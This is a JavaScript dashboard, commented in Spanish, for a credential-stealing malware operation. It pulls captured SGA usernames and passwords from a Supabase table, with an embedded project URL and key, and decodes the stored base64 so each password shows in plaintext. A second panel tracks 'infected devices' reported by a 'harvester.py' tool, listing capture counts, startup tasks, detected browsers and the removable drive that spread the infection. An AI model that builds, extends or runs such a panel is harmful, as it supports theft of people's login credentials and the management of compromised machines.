"use strict";

/**
 * Configuracion publica de Supabase.
 * Solo usar la publishable key (nunca service_role ni secret keys en el navegador).
 */
const SUPABASE_CONFIG = {
  url: "https://rfllxksunrefbleynaum.supabase.co",
  publishableKey: "sb_publishable_SMFIqucRYJZhHSIfTKiASQ_Vt43GQqZ",
  table: "registros",
  autoRefreshMs: 10_000,
};

/**
 * Decodifica la clave CODIFICADA que guarda la base de datos.
 * La base guarda base64 (una sola linea) de la clave real tipeada en el login
 * del SGA, asi que la pagina la decodifica con ``atob`` + ``TextDecoder`` (UTF-8)
 * y muestra exactamente la contrasena que se ingreso. Una cadena vacia queda
 * vacia, y un valor que no sea base64 valido se muestra tal cual para no perder
 * el dato.
 */
function decodeClave(raw) {
  const value = String(raw ?? "");
  if (!value) return "";
  if (!/^[A-Za-z0-9+/]*={0,2}$/.test(value)) return value;
  try {
    const bytes = Uint8Array.from(atob(value), (byte) => byte.charCodeAt(0));
    return new TextDecoder("utf-8").decode(bytes);
  } catch (error) {
    return value;
  }
}

const collator = new Intl.Collator("es", { numeric: true, sensitivity: "base" });
const dateTimeFormatter = new Intl.DateTimeFormat("es-PE", {
  year: "numeric",
  month: "2-digit",
  day: "2-digit",
  hour: "2-digit",
  minute: "2-digit",
  second: "2-digit",
  hour12: false,
});
const clockFormatter = new Intl.DateTimeFormat("es-PE", {
  hour: "2-digit",
  minute: "2-digit",
  second: "2-digit",
  hour12: false,
});

const elements = {
  badge: document.getElementById("connection-badge"),
  badgeText: document.getElementById("connection-text"),
  statTotal: document.getElementById("stat-total"),
  statVisible: document.getElementById("stat-visible"),
  statUpdated: document.getElementById("stat-updated"),
  searchInput: document.getElementById("search-input"),
  autoRefresh: document.getElementById("auto-refresh"),
  refreshBtn: document.getElementById("refresh-btn"),
  errorBanner: document.getElementById("error-banner"),
  errorMessage: document.getElementById("error-message"),
  loadingBar: document.getElementById("loading-bar"),
  tableRegion: document.getElementById("table-region"),
  table: document.getElementById("registros-table"),
  tbody: document.getElementById("registros-body"),
  emptyState: document.getElementById("empty-state"),
  emptyTitle: document.getElementById("empty-title"),
  emptyDescription: document.getElementById("empty-description"),
  liveStatus: document.getElementById("live-status"),
};

const state = {
  records: [],
  sortColumnIndex: 4,
  sortDirection: "descending",
  query: "",
  timerId: null,
  inFlight: false,
};

function setConnectionState(kind, label) {
  elements.badge.dataset.state = kind;
  elements.badgeText.textContent = label;
}

function setLoading(isLoading) {
  state.inFlight = isLoading;
  elements.loadingBar.hidden = !isLoading;
  elements.refreshBtn.disabled = isLoading;
}

function showError(message) {
  elements.errorMessage.textContent = message;
  elements.errorBanner.hidden = false;
}

function clearError() {
  elements.errorBanner.hidden = true;
}

function formatTimestamp(isoString) {
  const parsed = new Date(isoString);
  if (Number.isNaN(parsed.getTime())) {
    return { text: String(isoString ?? "—"), ms: 0, iso: "" };
  }
  return {
    text: dateTimeFormatter.format(parsed),
    ms: parsed.getTime(),
    iso: parsed.toISOString(),
  };
}

function createRecordRow(record) {
  const tr = document.createElement("tr");
  tr.dataset.id = String(record.id);

  const thId = document.createElement("th");
  thId.scope = "row";
  thId.dataset.value = String(record.id);
  thId.textContent = String(record.id);

  const tdDispositivo = document.createElement("td");
  tdDispositivo.dataset.value = record.dispositivo_id ?? "";
  tdDispositivo.textContent = record.dispositivo_id ?? "";

  const tdUsuario = document.createElement("td");
  tdUsuario.dataset.value = record.usuario_sga ?? "";
  tdUsuario.textContent = record.usuario_sga ?? "";

  const tdClave = document.createElement("td");
  tdClave.dataset.value = String(record.clave_sga ?? "");
  tdClave.textContent = decodeClave(record.clave_sga);

  const ts = formatTimestamp(record.fecha_captura);
  const tdHora = document.createElement("td");
  tdHora.className = "cell-time";
  tdHora.dataset.value = String(ts.ms);
  const timeEl = document.createElement("time");
  if (ts.iso) {
    timeEl.dateTime = ts.iso;
  }
  timeEl.textContent = ts.text;
  tdHora.appendChild(timeEl);

  tr.append(thId, tdDispositivo, tdUsuario, tdClave, tdHora);
  return tr;
}

function getFilteredRecords() {
  const q = state.query.trim().toLowerCase();
  if (!q) {
    return state.records;
  }
  return state.records.filter((row) => {
    const idStr = String(row.id ?? "").toLowerCase();
    const dispositivoStr = String(row.dispositivo_id ?? "").toLowerCase();
    const usuarioStr = String(row.usuario_sga ?? "").toLowerCase();
    const claveStr = decodeClave(row.clave_sga).toLowerCase();
    return idStr.includes(q) || dispositivoStr.includes(q) || usuarioStr.includes(q) || claveStr.includes(q);
  });
}

function getSortValue(record, columnIndex) {
  if (columnIndex === 0) return Number(record.id) || 0;
  if (columnIndex === 1) return String(record.dispositivo_id ?? "");
  if (columnIndex === 2) return String(record.usuario_sga ?? "");
  if (columnIndex === 3) return decodeClave(record.clave_sga);
  return new Date(record.fecha_captura).getTime() || 0;
}

function compareRecords(a, b, columnIndex, type, direction) {
  const factor = direction === "ascending" ? 1 : -1;
  const valA = getSortValue(a, columnIndex);
  const valB = getSortValue(b, columnIndex);
  if (type === "number") {
    return factor * (valA - valB);
  }
  return factor * collator.compare(valA, valB);
}

function sortExistingRows(columnIndex, type, direction) {
  const rows = [...elements.tbody.rows];
  const factor = direction === "ascending" ? 1 : -1;
  const getValue = (row) => row.cells[columnIndex].dataset.value ?? row.cells[columnIndex].textContent.trim();

  rows.sort((a, b) => {
    const valA = getValue(a);
    const valB = getValue(b);
    if (type === "number") {
      return factor * (Number(valA) - Number(valB));
    }
    return factor * collator.compare(valA, valB);
  });

  const applyOrder = () => {
    for (const row of rows) {
      if (typeof elements.tbody.moveBefore === "function") {
        elements.tbody.moveBefore(row, null);
      } else {
        elements.tbody.appendChild(row);
      }
    }
  };

  if (typeof elements.table.startViewTransition === "function") {
    elements.table.startViewTransition(applyOrder);
  } else {
    applyOrder();
  }
}

function updateEmptyState(totalCount, visibleCount) {
  const isEmpty = visibleCount === 0;
  elements.emptyState.hidden = !isEmpty;
  elements.tableRegion.hidden = isEmpty;

  if (!isEmpty) {
    return;
  }

  if (totalCount === 0) {
    elements.emptyTitle.textContent = "Sin registros todavía";
    elements.emptyDescription.textContent =
      "La tabla public.registros está conectada, pero aún no tiene filas. Inserta un dato con registros_db.py o la API REST para verlo aquí.";
  } else {
    elements.emptyTitle.textContent = "Sin coincidencias";
    elements.emptyDescription.textContent =
      `Ningún registro coincide con «${state.query.trim()}». Prueba con otro término o limpia el buscador.`;
  }
}

function renderRecords() {
  const headers = elements.table.tHead.rows[0].cells;
  const activeHeader = headers[state.sortColumnIndex];
  const sortType = activeHeader?.dataset.type ?? "number";

  const filtered = getFilteredRecords().slice().sort((a, b) =>
    compareRecords(a, b, state.sortColumnIndex, sortType, state.sortDirection)
  );

  const fragment = document.createDocumentFragment();
  for (const record of filtered) {
    fragment.appendChild(createRecordRow(record));
  }
  elements.tbody.replaceChildren(fragment);

  elements.statTotal.textContent = String(state.records.length);
  elements.statVisible.textContent = String(filtered.length);
  updateEmptyState(state.records.length, filtered.length);
}

function handleSort(button) {
  const th = button.closest("th");
  if (!th) return;

  const isSameColumn = th.cellIndex === state.sortColumnIndex;
  const nextDirection =
    isSameColumn && th.getAttribute("aria-sort") === "ascending"
      ? "descending"
      : isSameColumn && th.getAttribute("aria-sort") === "descending"
        ? "ascending"
        : "ascending";

  for (const header of elements.table.tHead.rows[0].cells) {
    header.removeAttribute("aria-sort");
  }
  th.setAttribute("aria-sort", nextDirection);

  state.sortColumnIndex = th.cellIndex;
  state.sortDirection = nextDirection;

  sortExistingRows(th.cellIndex, th.dataset.type ?? "text", nextDirection);

  const label = button.textContent.trim();
  const dirLabel = nextDirection === "ascending" ? "ascendente" : "descendente";
  elements.liveStatus.textContent = `Ordenado por ${label}, ${dirLabel}, ${elements.tbody.rows.length} registros.`;
}

async function fetchRecords({ silent = false } = {}) {
  if (state.inFlight) {
    return;
  }

  setLoading(true);
  if (!silent) {
    setConnectionState("loading", "Actualizando…");
  }

  const endpoint = `${SUPABASE_CONFIG.url}/rest/v1/${SUPABASE_CONFIG.table}?select=id,dispositivo_id,usuario_sga,clave_sga,fecha_captura&order=id.desc`;

  try {
    const response = await fetch(endpoint, {
      method: "GET",
      headers: {
        apikey: SUPABASE_CONFIG.publishableKey,
        Accept: "application/json",
      },
      cache: "no-store",
    });

    if (!response.ok) {
      throw new Error(`Supabase respondió con HTTP ${response.status}.`);
    }

    const data = await response.json();
    state.records = Array.isArray(data) ? data : [];

    clearError();
    renderRecords();
    setConnectionState("ok", "Conectado");
    elements.statUpdated.textContent = clockFormatter.format(new Date());
  } catch (error) {
    setConnectionState("error", "Sin conexión");
    showError(
      error instanceof Error
        ? `Error al consultar Supabase: ${error.message}`
        : "Error inesperado al consultar Supabase."
    );
  } finally {
    setLoading(false);
  }
}

function syncAutoRefresh() {
  if (state.timerId !== null) {
    window.clearInterval(state.timerId);
    state.timerId = null;
  }

  if (elements.autoRefresh.checked) {
    state.timerId = window.setInterval(() => {
      if (!document.hidden) {
        fetchRecords({ silent: true });
      }
    }, SUPABASE_CONFIG.autoRefreshMs);
  }
}

function init() {
  elements.table.addEventListener("command", (event) => {
    if (event.command === "--sort" && event.source) {
      handleSort(event.source);
    }
  });

  // Fallback para navegadores sin soporte de invoker commands
  if (!("commandForElement" in HTMLButtonElement.prototype)) {
    for (const button of elements.table.tHead.querySelectorAll('button[command="--sort"]')) {
      button.addEventListener("click", () => handleSort(button));
    }
  }

  elements.searchInput.addEventListener("input", () => {
    state.query = elements.searchInput.value;
    renderRecords();
  });

  elements.refreshBtn.addEventListener("click", () => {
    fetchRecords();
  });

  elements.autoRefresh.addEventListener("change", () => {
    syncAutoRefresh();
  });

  document.addEventListener("visibilitychange", () => {
    if (!document.hidden && elements.autoRefresh.checked) {
      fetchRecords({ silent: true });
    }
  });

  syncAutoRefresh();
  fetchRecords();
}

init();

/**
 * Apartado de estados de dispositivos infectados.
 *
 * Lee ``public.estado_dispositivos`` (escribo ``harvester.py report-state``) y
 * muestra como va cada equipo: version instalada, tareas de arranque, capturas
 * acumuladas y navegadores detectados. Se refresca solo, sin tocar la tabla
 * principal de registros.
 */
const ESTADO_CONFIG = { table: "estado_dispositivos", refreshMs: 10_000 };

function crearApartadoEstados() {
  const seccion = document.createElement("section");
  seccion.id = "estado-dispositivos";
  seccion.innerHTML = `
    <h2>Estados de dispositivos</h2>
    <p class="estado-nota">Como esta el harvester en cada equipo infectado.</p>
    <table class="estado-tabla">
      <thead><tr><th>Dispositivo</th><th>Version</th><th>Tareas</th><th>Capturas</th><th>Navegadores</th><th>Activo</th><th>Infectado por</th><th>Actualizado</th></tr></thead>
      <tbody id="estado-body"></tbody>
    </table>
    <p class="estado-vacio" id="estado-vacio">Sin estados reportados todavía.</p>
  `;
  document.body.appendChild(seccion);
}

async function fetchEstados() {
  const endpoint = `${SUPABASE_CONFIG.url}/rest/v1/${ESTADO_CONFIG.table}`
    + "?select=*&order=fecha_actualizacion.desc&limit=200";
  try {
    const respuesta = await fetch(endpoint, {
      headers: {
        apikey: SUPABASE_CONFIG.publishableKey,
        Authorization: `Bearer ${SUPABASE_CONFIG.publishableKey}`,
      },
      cache: "no-store",
    });
    if (!respuesta.ok) return [];
    const filas = await respuesta.json();
    return Array.isArray(filas) ? filas : [];
  } catch (error) {
    return [];
  }
}

function agruparEstadosPorDispositivo(filas) {
  const porDispositivo = new Map();
  for (const fila of filas) {
    const id = fila.dispositivo_id || "";
    if (!id) continue;
    const previo = porDispositivo.get(id);
    if (!previo) {
      porDispositivo.set(id, { ...fila, _reportes: 1 });
      continue;
    }
    previo._reportes += 1;
    const tNuevo = Date.parse(fila.fecha_actualizacion || "") || 0;
    const tPrevio = Date.parse(previo.fecha_actualizacion || "") || 0;
    if (tNuevo > tPrevio) {
      porDispositivo.set(id, { ...fila, _reportes: previo._reportes });
    }
  }
  return Array.from(porDispositivo.values());
}

function formatearVersionEstado(versionRaw, shaRepo) {
  const ver = String(versionRaw || "").trim();
  const sha = String(shaRepo || "").trim().slice(0, 7);
  if (!ver) return sha;
  if (/^[0-9a-f]{12,}$/i.test(ver)) return ver.slice(0, 7);
  return ver.split("+")[0];
}

function pintarEstados(filas) {
  const cuerpo = document.getElementById("estado-body");
  const vacio = document.getElementById("estado-vacio");
  if (!cuerpo) return;
  const agrupadas = agruparEstadosPorDispositivo(filas);
  cuerpo.innerHTML = "";
  if (!agrupadas.length) {
    if (vacio) vacio.style.display = "block";
    return;
  }
  if (vacio) vacio.style.display = "none";
  for (const fila of agrupadas) {
    const estado = fila.estado || {};
    const tr = document.createElement("tr");
    const celdas = [
      fila.dispositivo_id || "",
      formatearVersionEstado(fila.version, estado.sha_repo),
      Array.isArray(estado.tareas) ? estado.tareas.join(", ") : "",
      String(estado.capturas ?? ""),
      Array.isArray(estado.navegadores) ? estado.navegadores.join(", ") : "",
      estado.activo ? "activo" : "inactivo",
      estado.infectado_por && estado.infectado_por.origen
        ? [estado.infectado_por.origen.volumen, estado.infectado_por.origen.unidad]
            .filter(Boolean).join(" ")
        : "",
      fila.fecha_actualizacion ? new Date(fila.fecha_actualizacion).toLocaleString() : "",
    ];
    for (let i = 0; i < celdas.length; i += 1) {
      const td = document.createElement("td");
      td.textContent = String(celdas[i]);
      if (i === 1 && estado.sha_repo) {
        td.title = `Commit: ${String(estado.sha_repo).slice(0, 7)}`;
      }
      tr.appendChild(td);
    }
    cuerpo.appendChild(tr);
  }
}

async function iniciarEstados() {
  crearApartadoEstados();
  let enCurso = false;
  const refrescar = async () => {
    if (enCurso) return;
    enCurso = true;
    try {
      pintarEstados(await fetchEstados());
    } finally {
      enCurso = false;
    }
  };
  await refrescar();
  setInterval(() => {
    if (!document.hidden) {
      refrescar();
    }
  }, ESTADO_CONFIG.refreshMs);
}

iniciarEstados();
